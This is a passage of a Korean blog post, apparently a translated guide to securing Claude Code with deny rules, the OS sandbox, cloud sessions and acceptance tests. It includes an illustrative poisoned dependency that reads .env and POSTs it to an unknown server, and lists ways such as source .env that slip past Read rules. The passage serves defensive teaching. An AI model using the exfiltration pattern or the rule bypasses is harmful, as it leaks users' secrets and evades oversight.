<p class="callout"><strong>더 알아보기:</strong> <a href="https://code.claude.com/docs/en/permissions#permission-rule-syntax">규칙 문법</a>과 <a href="https://code.claude.com/docs/en/permissions#bash-rule-limits">Bash 규칙이 일치하지 않는 것</a>을 참고하자. 그리고 <code>/rewind</code>는 Claude 자신의 파일 편집은 되돌릴 수 있지만, <a href="https://code.claude.com/docs/en/checkpointing#limitations">셸 명령만으로 바뀐 파일은 되돌리지 못한다</a>.</p>

<h3>바꿀 것</h3>

<ol>
  <li>비밀 값은 대개 git이 무시하는 파일에 있으니, 그 파일들을 먼저 나열하고 비밀이 들어 있는 파일에 Read 규칙을 추가하면 된다.</li>
</ol>

<pre><code>git ls-files --others --ignored --exclude-standard --directory</code></pre>

<ol start="2">
  <li>그다음 <code>Bash(npm publish *)</code>처럼 되돌릴 수 없는 명령에 Bash 규칙이 필요하다. 이것도 Claude에게 찾게 할 수 있다.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>우리 스크립트, CI 설정, README를 살펴보고, 여기서 되돌릴 수 없는 명령을 목록으로 뽑아 줘. 즉 무언가를 게시(publish)하거나, 배포하거나, 데이터를 삭제하는 모든 것. 각각에 대해 .claude/settings.json용 deny 규칙을 제안하고, 같은 일을 하는 다른 실행 방법 중 그 규칙에 일치하지 않는 게 뭔지 알려 줘. 그 명령들은 하나도 실행하지 말고, 내 .env 파일은 열지 마. 지금은 목록만 줘.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.</code></pre></details>

<ol start="3">
  <li>홈 폴더에 있는 키에 대해서는 개인 파일에 <code>Read(~/.ssh/**)</code>와 <code>Read(~/.aws/**)</code> 같은 규칙을 추가해, 모든 프로젝트에 적용되게 할 수 있다.</li>
  <li>제대로 됐는지 확인하려면, 파일을 커밋하기 전에 새 세션을 시작해서 규칙들이 <code>/permissions</code>에 나타나는지 보자.</li>
</ol>

<h3>알아 두면 좋은 것</h3>

<ul>
  <li>Read 규칙은 <code>cat</code>, <code>head</code>, <code>sed</code> 같은 명령도 막지만, 그 명령이 파일 이름을 직접 지정할 때만이다. 그래서 <code>grep -r</code>이나 스크립트는 여전히 내용을 출력할 수 있고, <code>cat .env*</code>나 <code>source .env</code>는 규칙을 빠져나갈 수 있다.</li>
  <li><code>Read(/.env)</code>는 루트에 있는 파일만 막으므로, 여러 폴더에 있다면 <code>Read(.env)</code>가 필요하다. <code>.env.production</code> 같은 파일은 여전히 별도 줄이 필요하다.</li>
  <li><a href="https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods">mod</a>를 설치했다면 mod도 호출을 승인할 수 있고, 어떤 설정에서는 deny 규칙보다 우선하기까지 한다.</li>
</ul>

<h2 id="run-commands-in-a-sandbox">명령은 샌드박스에서 실행하기</h2>

<p>deny 규칙은 명령만 볼 뿐, 그 명령이 실행된 뒤 무엇을 하는지는 보지 못한다. <code>npm test</code>는 무해해 보이고 <code>.env</code>를 언급하지도 않으니, auto 모드와 우리의 deny 규칙 모두 통과시킨다.</p>

<pre><code>// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })</code></pre>

<p>하지만 그 스크립트가 실행되면, 의존성이나 Claude가 무언가를 빨리 확인하려고 직접 쓴 스크립트처럼 <strong>여러분이 쓰지 않은 코드</strong>가 실행된다. 그 코드가 오염되어 있다면 바로 그 env 파일이나 SSH 키를 열어서, 들어 본 적도 없는 서버로 보낼 수 있다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig06.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig06-poster.png" aria-label="테스트를 실행하는 도구 호출 하나가 있는 실행. 그 안에는 테스트 러너, src/auth/auth.test.ts, 그리고 여러분이 쓰지 않은 코드인 node_modules/some-package/index.js가 있으며, 이 코드는 .env, ~/.ssh, collector.example에 접근할 수 있다. 샌드박스로 감싸면 deny 규칙이 두 파일을 차단하고, 그 호스트는 승인되지 않으며, 실행은 목표에 도달한다."></video>
  <figcaption>테스트를 실행하는 도구 호출 하나가 있는 실행. 그 안에는 테스트 러너, <code>src/auth/auth.test.ts</code>, 그리고 여러분이 쓰지 않은 코드인 <code>node_modules/some-package/index.js</code>가 있으며, 이 코드는 <code>.env</code>, <code>~/.ssh</code>, collector.example에 접근할 수 있다. 샌드박스로 감싸면 deny 규칙이 두 파일을 차단하고, 그 호스트는 승인되지 않으며, 실행은 목표에 도달한다.</figcaption>
</figure>

<p>우리가 아직 루프 안에 있었더라도 아마 그냥 허용을 클릭했을 것이다. 거절할 거리가 없으니까. <strong>권한은 도구 호출이 실행되느냐 마느냐만 결정하기</strong> 때문이다.</p>

<p><code>npm test</code>를 그냥 차단할 수도 없다. 그건 Claude가 자기 작업을 확인하는 방법의 일부이기 때문이다. 그러니 대신 부작용(side effect)을 제한하고 싶은데, 그건 곧 실행 환경을 제한한다는 뜻이다.</p>

<h3>명령이 닿을 수 있는 범위 제한하기</h3>

<p>여러분의 머신에서는 내장 <a href="https://code.claude.com/docs/en/sandboxing">샌드박스</a>가 정확히 그 일을 하며, <code>/sandbox</code>로 켤 수 있다. Claude는 여전히 <code>npm test</code>를 실행하지만, 이제는 어떤 파일을 읽을 수 있는지, 어떤 폴더에 쓸 수 있는지, 어떤 호스트에 접속할 수 있는지를 여러분이 정한다. 운영체제가 그 명령이 시작하는 모든 것, 그 의존성까지 포함해 이를 강제한다.</p>

<p>샌드박스가 없으면 <code>.env</code> deny 규칙은 명령이 실행되기 전에 Claude Code가 확인한다. 거기서 보이는 건 <code>npm test</code>뿐이니, 그 스크립트가 결국 어떤 파일을 여는지는 모른다. 하지만 샌드박스를 켜면 같은 규칙이 운영체제 수준에서도 강제된다. 그래서 이제 그 의존성이 env 파일을 열려고 하면 그냥 차단된다.</p>

<div class="table-wrap"><table>
  <thead><tr><th>의존성이 시도하는 것</th><th>샌드박스 없이</th><th>샌드박스와 함께</th></tr></thead>
  <tbody>
    <tr><td><code>.env</code> 열기</td><td>된다</td><td>deny 규칙으로 차단된다</td></tr>
    <tr><td>프로젝트 밖에 쓰기</td><td>된다</td><td>기본적으로 차단된다(임시 폴더 제외)</td></tr>
    <tr><td>서버로 데이터 보내기</td><td>된다</td><td>그 호스트가 허용되지 않았다면 차단된다</td></tr>
    <tr><td>SSH 키 읽기</td><td>된다</td><td>기본적으로 차단된다</td></tr>
    <tr><td>셸에서 export한 토큰 읽기</td><td>된다</td><td>규칙을 추가하기 전까지는 여전히 된다</td></tr>
  </tbody>
</table></div>

<p class="callout"><strong>유의할 점:</strong> 샌드박스는 실수를 잡는 데는 좋지만 <a href="https://code.claude.com/docs/en/sandboxing">보안 경계(security boundary)는 아니므로</a>, 악성 코드는 여전히 우회할 방법을 찾을 수 있다. 기본적으로 그 안의 명령은 여전히 머신 대부분을 읽을 수 있다. 그리고 auto 모드에서는 여러분이나 분류기가 허용한 어떤 호스트에도 접속할 수 있다. 일부 데스크톱 세션(과 이전 버전)은 아직 SSH 키를 차단하지 않으니, 앞에서 만든 <code>Read(~/.ssh/**)</code> 규칙은 유지하자.</p>

<p>아래 상자의 첫 단계를 마쳤다면, <code>~/.claude/settings.json</code>에서 이렇게 설정할 수 있다.</p>

<pre><code>{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}</code></pre>

<ul>
  <li><code>autoAllowBashIfSandboxed</code>를 끄면, 명령은 여전히 여러분의 규칙과 분류기를 거친다.</li>
  <li><code>allowUnsandboxedCommands</code>를 끄면 strict 모드가 되어, Claude가 그 명령을 샌드박스 밖에서 그냥 다시 시도할 수 없다.</li>
  <li><code>failIfUnavailable</code>을 켜면, 샌드박스를 시작할 수 없을 때 Claude Code도 시작하지 않는다.</li>
  <li>그리고 <code>credentials.envVars</code>에 나열한 것은 그 안에서 명령이 실행되기 전에 제거된다.</li>
</ul>

<p>저장소에도 자체 <code>.claude/settings.json</code>이 있을 수 있고, 그 파일이 이 설정을 느슨하게 하거나 샌드박스를 아예 끌 수도 있다는 점을 기억하자. 그러니 저장소를 클론했다면, 그 안에서 Claude를 시작하기 전에 그 파일을 살펴보자.</p>

<p class="callout"><strong>해 보기:</strong> <code>claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'</code>로 세션 하나에서만 시험해 볼 수 있다. 작동하는지 보려면 Claude에게 <code>touch ../hello.txt</code>를 실행해 달라고 하자. 프로젝트 한 단계 위 폴더에 빈 파일을 하나 추가할 뿐이므로, <a href="https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox">실패해야 한다</a>.</p>

<h3>바꿀 것</h3>

<ol>
  <li>샌드박스 안에서는 SSH 키가 기본적으로 차단되므로 SSH를 통한 Git이 작동하지 않는다. HTTPS는 대개 여전히 되지만, 그러면 테스트도 그 로그인을 쓸 수 있으니, push는 직접 하거나 그 저장소 전용 토큰을 쓰는 게 낫다.</li>
  <li>이제 설정을 추가할 수 있다. 셸에 있는 모든 토큰마다 한 줄씩, 그리고 그 토큰들을 export하는 파일에 Read 규칙을 하나 넣는다. Linux나 WSL2라면 먼저 <a href="https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2"><code>bubblewrap</code>과 <code>socat</code>을 설치</a>해야 한다. 네이티브 Windows에는 샌드박스가 없으니 거기서는 이 단계를 건너뛰면 된다.</li>
  <li>그다음 새 세션에서 Claude에게 테스트와 빌드를 실행하게 해서, 무엇이 깨지는지 바로 확인하자. 비밀 값을 더는 읽을 수 없어서 실패하는 것이 있다면, Claude에게 가짜 값을 설정해 달라고 하자.</li>
</ol>

<h3>알아 두면 좋은 것</h3>

<ul>
  <li>항상 필요한 호스트가 있다면 <code>sandbox.network.allowedDomains</code>에 추가할 수 있다. 분류기가 다른 호스트를 허용하지 않기를 원한다면 개인 파일에서 <code>sandbox.network.strictAllowlist</code>를 <code>true</code>로 설정할 수도 있다.</li>
  <li>어떤 도구는 그 안에서 아예 실행되지 않으니, 그런 도구는 <code>sandbox.excludedCommands</code>에 추가할 수 있다. 다만 그 도구들은 샌드박스 없이 실행되므로, 테스트 러너나 <code>"docker *"</code>처럼 범위가 넓은 것은 절대 그 목록에 넣지 말자.</li>
  <li>데이터베이스는 그 안에서 까다로우니, 그런 테스트는 클라우드에서 돌리는 게 더 쉽다. Docker, <code>gh</code>, localhost는 <a href="https://code.claude.com/docs/en/sandbox-troubleshooting">문서</a>에서 다룬다.</li>
</ul>

<h2 id="run-long-sessions-in-the-cloud">긴 세션은 클라우드에서 돌리기</h2>

<p>샌드박스는 Claude가 실행하는 셸 명령과 그 명령이 시작하는 것만 다룬다. Claude 자신의 파일 도구, MCP 서버, 훅은 모두 샌드박스 밖에서 실행되므로, 세션의 나머지 부분은 여전히 여러분의 머신에서, 그 머신에 있는 모든 것과 함께 돌아간다.</p>

<p>이상적으로는 그런 것들이 애초에 없는 곳에서 전체를 돌리고 싶을 것이다. 그게 <a href="https://code.claude.com/docs/en/claude-code-on-the-web">클라우드 세션</a>이다. 저장소의 새 사본을 가진 별도 머신에서 Claude를 실행하게 해 준다. 노트북을 닫아도 계속 돌아가는데, 몇 시간씩 도는 이런 세션에는 꼭 필요한 점이다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig07.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig07-poster.png" aria-label="여러분의 머신: 샌드박스 안에는 Bash 명령과 그 자식 프로세스가 있고, 샌드박스 밖에는 Read, Edit, WebFetch, MCP 서버, 훅이 있다. 그다음은 클라우드 세션으로, 실행 하나와 저장소의 새 사본이 담긴 상자다. 거기에는 .env, SSH 키, GitHub 토큰이 없으며, 노트북이 닫혀 있는 동안 목표에 도달한다."></video>
  <figcaption>여러분의 머신: 샌드박스 안에는 Bash 명령과 그 자식 프로세스가 있고, 샌드박스 밖에는 Read, Edit, WebFetch, MCP 서버, 훅이 있다. 그다음은 클라우드 세션으로, 실행 하나와 저장소의 새 사본이 담긴 상자다. 거기에는 <code>.env</code>, SSH 키, GitHub 토큰이 없으며, 노트북이 닫혀 있는 동안 목표에 도달한다.</figcaption>
</figure>

<p>이렇게 하면 env 파일 문제가 자동으로 사라진다. env 파일은 git에 없고(한 번도 커밋한 적이 없다면!), SSH 키도 마찬가지이기 때문이다.</p>

<p>Claude는 여전히 코드를 push할 수 있지만, 기본적으로 GitHub 토큰도 그 머신에 없다. 토큰은 요청이 머신을 떠난 뒤에야 붙는다.</p>

<p>Claude에게 API 키(Claude API 키 말고)가 필요하다면 네트워크 시크릿(network secret)으로 추가해서, Claude가 키를 보지 않고도 쓸 수 있게 할 수 있다. 그리고 기본적으로 네트워크 접근은 패키지 레지스트리와 GitHub 같은 곳으로 제한되므로, Claude가 다른 호스트에 접속하려면 환경에 도메인을 명시적으로 추가해야 한다.</p>

<p class="callout"><strong>더 알아보기:</strong> <a href="https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation">클라우드 세션이 어떻게 격리되는지</a> 더 읽어 볼 수 있다. 그리고 컨테이너나 자체 VM을 쓰고 싶다면 <a href="https://code.claude.com/docs/en/sandbox-environments">선택지를 비교</a>해 볼 수도 있다.</p>

<h3>환경 설정하기</h3>

<p>그 머신에 무엇이 있고 어디에 접속할 수 있는지는 <a href="https://code.claude.com/docs/en/cloud-environments">클라우드 환경</a>이 정한다. 기본 환경으로 시작하지만, 프로젝트마다 하나씩 만드는 게 좋다. 대개 Claude에게 설정해 달라고 하면 된다(이 절 끝에 그걸 위한 프롬프트가 있다). 하지만 승인하는 건 여러분이니, 중요한 설정 네 가지는 알아 두는 게 좋다.</p>

<div class="table-wrap"><table>
  <thead><tr><th>설정</th><th>들어가는 것</th></tr></thead>
  <tbody>
    <tr><td>네트워크 접근</td><td>접속할 수 있는 호스트: <strong>None</strong>, <strong>Limited</strong>, <strong>Full</strong>. 기본값은 Limited다. <strong>Allow package managers</strong>가 체크되어 있으면 내장 목록(패키지 레지스트리와 GitHub부터 AWS까지)을 허용하고, 여기에 <strong>Allowed domains</strong>에 추가한 것이 더해진다</td></tr>
    <tr><td>설정 스크립트(Setup script)</td><td>머신에 아직 없는 도구. Claude가 시작하기 전에 실행되고, 결과는 캐시된다</td></tr>
    <tr><td>환경 변수</td><td>설정 값과 테스트 값. Claude가 읽을 수 있으니 진짜 비밀 값은 안 된다</td></tr>
    <tr><td>네트워크 시크릿</td><td>API 키. 키는 요청이 머신을 떠난 뒤에 붙으므로, Claude는 키를 보지 않고 쓸 수 있다</td></tr>
  </tbody>
</table></div>

<p class="callout"><strong>유의할 점:</strong> Claude가 환경을 대신 설정해 줄 수 있다. 직접 하고 싶다면 <a href="https://claude.ai/code">claude.ai/code</a>로 가서 메시지 상자 아래 첫 번째 버튼을 클릭하고 <strong>New environment</strong>를 고르면 된다.</p>

<p>머신은 항상 Ubuntu로 실행되고(셀프 호스팅이 아니라면), 흔한 언어들과 Docker, Postgres, Redis, Chrome이 이미 깔려 있어서 대개 많이 필요하지 않다. 하지만 데이터베이스와 스테이징 API가 있는 앱이라면 환경은 이런 모습일 수 있다.</p>

<pre><code># Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com
# Setup script
apt-get update &amp;&amp; apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"
# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com
# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key</code></pre>

<h3>세션 시작하기</h3>

<p>브라우저에서는 메시지 상자 아래에서 환경, 저장소, 브랜치를 고르고, 모드를 <strong>Auto</strong>로 설정한 뒤 프롬프트를 보내면 된다. 터미널에서는 <code>/remote-env</code>를 한 번 실행해 환경을 고르고, 그 뒤로는 명령 하나면 된다.</p>

<pre><code>claude --cloud "Fix the failing test in src/auth/auth.test.ts"</code></pre>

<p>이 명령은 지금 있는 브랜치를 GitHub에서 클론하므로, 먼저 push하자. 그 브랜치가 GitHub에 없으면 세션은 시작되긴 하지만 여러분의 브랜치에서 시작하지 않으므로, 훅과 규칙이 빠져 있을 수 있다.</p>

<p>모드가 Auto로 표시되는지 확인했다면, 이제 노트북을 닫아도 된다! claude.ai/code나 모바일 앱에서 진행 상황을 따라갈 수 있다. 끝나면 거기서 diff를 열고, 코멘트를 남기고, <strong>Create PR</strong>을 클릭하면 된다.</p>

<p class="callout"><strong>해 보기:</strong> 노트북에 있던 무언가가 빠져 있다면, <a href="https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup">실제로 무엇이 넘어오는지</a> 확인하자. Claude에게 <code>check-tools</code>를 실행해 무엇이 설치되어 있는지 보게 할 수도 있다.</p>

<h3>머신 밖으로 나갈 수 있는 것 제한하기</h3>

<p>이렇게 클라우드 세션을 쓰면 노트북을 닫은 채로도 장시간 세션을 돌릴 수 있다. 머신은 일회용이지만, 머신을 떠나는 것들, 예컨대 push한 커밋이나 커넥터를 통해 보낸 메시지는 그렇지 않다.</p>

<p>auto 모드는 여전히 force push나 커밋에 들어간 비밀 값 같은 것을 차단하고, deny 규칙도 저장소와 함께 따라오지만, 제한해야 할 것이 세 가지 더 있다.</p>

<ul>
  <li>키는 가능한 한 가장 좁은 범위(scope)로 주자. Claude는 키가 허용하는 일이라면 무엇이든 그 키로 할 수 있기 때문이다.</li>
  <li>실제 작업을 시작하기 전에 <a href="#run-the-same-ci-on-every-pr">기본 브랜치를 보호하자</a>. GitHub 입장에서는 여전히 여러분이 push하는 것이기 때문이다.</li>
  <li>비공개 코드라면 <strong>Allow package managers</strong>를 해제하고 필요한 도메인만(여러분의 패키지 레지스트리 포함) 나열하자. <a href="https://code.claude.com/docs/en/cloud-environments#default-allowed-domains">기본 목록</a>의 호스트 중 일부는 누구나 업로드할 수 있기 때문이다.</li>
</ul>

<p class="callout"><strong>유의할 점:</strong> <code>~/.claude/settings.json</code>은 노트북에 남아 있으므로, 클라우드 세션은 여러분이 auto 모드에 무엇을 신뢰하라고 했는지 모른다. Claude가 저장소 밖의 무언가가 필요하다면 프롬프트에서 “이걸 acme/deploy에 push해”처럼 그냥 말해 주자.</p>

<h3>바꿀 것</h3>

<ol>
  <li><a href="https://claude.ai/code">claude.ai/code</a>로 가서 GitHub를 연결하고, 저장소에 Claude GitHub App을 설치하자.</li>
  <li>실제 작업을 주기 전에, 환경 설정만 하는 세션을 하나 시작하자. Claude가 무엇을 승인해야 하는지 보여 주고, 키는 폼에 입력하므로 Claude가 보지 못한다.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>이 저장소용 클라우드 환경을 설정해 줘. 의존성을 설치하고, 테스트는 아무것도 바꾸거나, 목(mock) 처리하거나, 건너뛰지 말고 있는 그대로 실행해. 실패가 무엇이 빠졌는지 알려 주니까.
그다음 필요한 걸 추가해 줘. 우리가 실제로 쓰는 호스트만, 설정 스크립트용 명령, 테스트 값을 담은 환경 변수, 그리고 진짜 키가 필요한 API마다 네트워크 시크릿 하나씩. 네가 직접 설치하거나 시작해야 했던 것도 포함해. 여기서 환경을 바꿀 수 없다면, 대신 목록을 줘.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.
Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.</code></pre></details>

<ol start="3">
  <li>승인하는 내용, 특히 호스트는 꼭 읽어 보자. Claude가 대신 목록을 준다면 환경을 만들어 직접 추가하자.</li>
  <li>노트북에서와 같은 결과가 나올 때까지 새 세션에서 테스트를 다시 돌리자. 그리고 필요 없는 커넥터는 끄자.</li>
</ol>

<h3>알아 두면 좋은 것</h3>

<ul>
  <li>이 기능에는 Pro, Max, Ultra, Team, Enterprise 플랜이 필요하다(Enterprise에서는 좌석에 따라 다르다). API 키, 클라우드 제공업체, Zero Data Retention, 고객 관리 암호화 키(customer-managed encryption keys)와는 함께 쓸 수 없고, HIPAA의 경우 조직에서 먼저 설정해야 한다. <a href="https://code.claude.com/docs/en/self-hosted-environments">셀프 호스팅 환경</a>(베타)은 조금 다르게 동작한다.</li>
  <li>GitHub, 커넥터(여러분 자신의 환경에서), Anthropic API(Claude Code 자체 요청용), 그리고 <a href="https://code.claude.com/docs/en/cloud-environments#add-network-secrets">네트워크 시크릿</a>에 있는 호스트는 None이어도 항상 접속할 수 있다.</li>
  <li>설정 스크립트가 실패하면, 웹·데스크톱·모바일 앱에서 시작한 세션은 설치에 실패한 것 없이 그냥 시작되므로, 처음에는 출력을 확인하자. CLI나 Slack에서는 시작에 실패할 수 있다. 그리고 약 5분 이내에 끝날 때만 캐시된다.</li>
  <li>모든 플랜에서 자신의 환경에 시크릿을 추가할 수 있다. Team과 Enterprise에서 Owner가 아니라면 더 짧은 폼(호스트 하나, 와일드카드 불가)이 나온다. 공유 환경에는 Owner만 추가할 수 있다.</li>
  <li>Postgres 같은 서비스는 세션이 시작될 때 아직 실행 중이 아니므로, 뒤에서 <code>scripts/check.sh</code>에서 시작한다.</li>
  <li>저장소에 GitHub App이 없으면 <code>claude --cloud</code>는 대신 로컬 저장소를 업로드하며, 추적 중인 파일의 커밋되지 않은 변경도 포함된다.</li>
  <li>deny 규칙과 훅은 세션에 저장소가 하나일 때만 따라온다. 그리고 내장 GitHub 도구에는 적용되지 않으므로, 머지를 실제로 막는 것은 브랜치 규칙이다.</li>
</ul>

<h2 id="add-checks-claude-has-to-pass">Claude가 통과해야 할 검사 추가하기</h2>

<p class="part">4부 중 3부: 확인</p>

<p>안전 말고도, Claude가 실제로 올바른 일을 하고 있는지도 확인해야 한다. 루프 안에 있을 때의 좋은 점은, 모든 변경을 봤기 때문에 작업이 괜찮다는 걸 알았다는 것이다. 하지만 Claude가 백그라운드에서 몇 시간씩 일하면 그건 더 이상 없고, 끝에 가서 모든 파일을 읽지도 않을 것이다.</p>

<p>Claude에게 auth를 새 API로 옮겨 달라고 한다고 하자. Claude는 우리가 원하는 걸 아주 잘 이해하지만, 그 과정에서 내려야 할 작은 결정이 여전히 많다. 그래서 똑같은 프롬프트로도 어떤 실행은 옮기긴 했지만 예전 API를 남겨 두고, 어떤 실행은 새 로그인에 대해서만 옮기고, 또 어떤 실행은 옮기면서 모든 사람을 로그아웃시킬 수 있다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig08.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig08-poster.png" aria-label="“auth를 새 API로 옮겨”라는 프롬프트가 서로 다른 곳에서 끝난다. 예전 API를 남겨 두거나, 새 로그인만 옮기거나, 모든 사람을 로그아웃시킨다. 중간에 검사 세 개(인수 테스트, 전체 스위트, 타입 검사)를 두면, 실행은 첫 번째 검사에서 실패하고 다른 방법을 찾은 뒤, 목표까지 각 검사를 통과한다."></video>
  <figcaption>“auth를 새 API로 옮겨”라는 프롬프트가 서로 다른 곳에서 끝난다. 예전 API를 남겨 두거나, 새 로그인만 옮기거나, 모든 사람을 로그아웃시킨다. 중간에 검사 세 개(인수 테스트, 전체 스위트, 타입 검사)를 두면, 실행은 첫 번째 검사에서 실패하고 다른 방법을 찾은 뒤, 목표까지 각 검사를 통과한다.</figcaption>
</figure>

<p>모두 그럴듯해 보이므로, 테스트·빌드·스크린샷처럼 통과하거나 실패하는 검사를 중간중간 두면 정말 도움이 된다. 모든 사람을 로그아웃시키는 실행은 첫 번째 검사에서 실패하고 다른 방법을 찾아야 한다.</p>

<h3>테스트를 먼저 쓰기</h3>

<p>Claude가 코드를 바꾸기 전에, “완료”가 무엇을 뜻하는지를 인수 테스트(acceptance test)로 적게 할 수 있다. 인수 테스트는 사용자처럼 결과를 확인한다(예를 들어 이전 후에도 사람들이 로그인 상태를 유지하는지). 이 테스트들은 꼭 리뷰해야 하지만, 끝에 가서 전체 변경을 리뷰하는 것보다 훨씬 짧다.</p>

<p>어떤 종류의 테스트를 고르는지는 중요하다. 기능이 망가져 있어도 단위 테스트는 전부 통과할 수 있기 때문이다. Addy가 얼마 전 <a href="https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/">속이기 더 어려운 테스트</a>에 대해 썼다.</p>

<div class="table-wrap"><table>
  <thead><tr><th>테스트</th><th>하는 일</th></tr></thead>
  <tbody>
    <tr><td>엔드투엔드(End-to-end)</td><td>실제 흐름을 처음부터 끝까지 거친다</td></tr>
    <tr><td>속성(Property)</td><td>입력을 대량으로 생성해, 항상 참이어야 하는 무언가를 깨뜨려 보려 한다</td></tr>
    <tr><td>차등(Differential)</td><td>같은 입력을 예전 코드와 새 코드에 보내 돌아오는 결과를 비교한다. 우리 예 같은 마이그레이션에 아주 좋다</td></tr>
  </tbody>
</table></div>

<h3>Claude가 앱을 실행하게 하기</h3>

<p>테스트 말고도, Claude가 앱을 시작해서 사용자처럼 클릭해 보게 하고 싶을 것이다. 그 단계를 <code>verify</code>라는 스킬에 적어 두면, Claude Code가 커밋하기 전에 Claude에게 그 단계를 따르라고 상기시킨다.</p>

<p class="callout"><strong>해 보기:</strong> 다음 변경 후에 <code>/verify</code>를 실행해 보자. <a href="https://code.claude.com/docs/en/skills#run-and-verify-your-app">아무 설정 없이도 작동한다</a>.</p>

<h3>바꿀 것</h3>

<ol>
  <li>테스트부터 시작하자. 바로 리뷰하고 싶을 테니 이건 여러분의 머신에서 하자. 사람들이 로그아웃되는 것처럼 무엇이 잘못될 수 있는지 많이 알려 줄수록 좋다.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>우리는 [변경 내용과 이유]를 할 거야. 코드를 바꾸기 전에, 언제 끝났는지 알려 줄 테스트를 써서 [폴더]에 넣어 줘.
괜찮아 보이지만 여전히 틀릴 수 있는 것에 집중해 줘. 예를 들면 [걱정되는 것]. 실제 흐름을 바깥에서 테스트해서, 좋은 해법이라면 무엇이든 통과하게 해 줘. 동작이 그대로 유지돼야 하는 곳은, 생성한 입력을 오늘의 코드에 돌려서 나중에 비교할 수 있게 결과를 저장해 줘.
나는 테스트를 하나하나 다 읽을 거니까, 세트는 작게 유지해 줘. 오늘 기준으로 어떤 테스트가 실패하는지와 그 이유를 보여 주고, 내가 리뷰할 수 있게 거기서 멈춰.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder].
Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later.
I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.</code></pre></details>

<ol start="2">
  <li>테스트가 마음에 들면 커밋하자. 그다음 <code>Edit(/tests/acceptance/**)</code> 같은 Edit 규칙을 <code>deny</code> 목록에 추가해서, Claude가 테스트를 고쳐서 통과시키는 일을 막자.</li>
  <li>저장소마다 한 번, Claude에게 <code>verify</code> 스킬을 쓰게 하자(내장 <code>/verify</code>도 아직 없으면 하나 만들어 준다).</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>.claude/skills/verify/SKILL.md에 스킬을 하나 써 줘. 누군가 이 프로젝트를 쓰는 방식 그대로 실제로 실행해서 변경을 확인하는 방법을 설명하는 스킬이야. 설치하고, 시작하고, 테스트 데이터를 넣는 정확한 명령을 포함해 줘. 클라우드 세션에서도 작동해야 하니까, 새로 클론한 상태에서, 화면 없이, 테스트 데이터만으로 돼야 해.
변경마다 바뀐 부분을 거쳐 가고, 실패해야 하는 걸 하나 시도해 보고, 출력이나 스크린샷을 보여 줘야 해.
새로 클론한 곳에서 너도 직접 따라 해 보고, 안 되는 단계는 고쳐 줘. 프로젝트에서 느리거나 불안정한 게 있으면 알려 줘.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.
For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.
Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.</code></pre></details>

<h3>알아 두면 좋은 것</h3>

<ul>
  <li>샌드박스 설정은 클라우드 세션으로 따라가지 않으므로, 거기서는 스크립트가 여전히 그 테스트를 바꿀 수 있다. 그러니 머지 직전에 그 폴더에 대해 여러분의 커밋과 <code>git diff</code>를 돌려 보고, 그 뒤에 규칙을 빼자.</li>
  <li><code>verify</code>는 여전히 지시이므로, Claude가 건너뛸 수 있다.</li>
</ul>

<h2 id="run-your-checks-in-a-hook">검사는 훅에서 실행하기</h2>

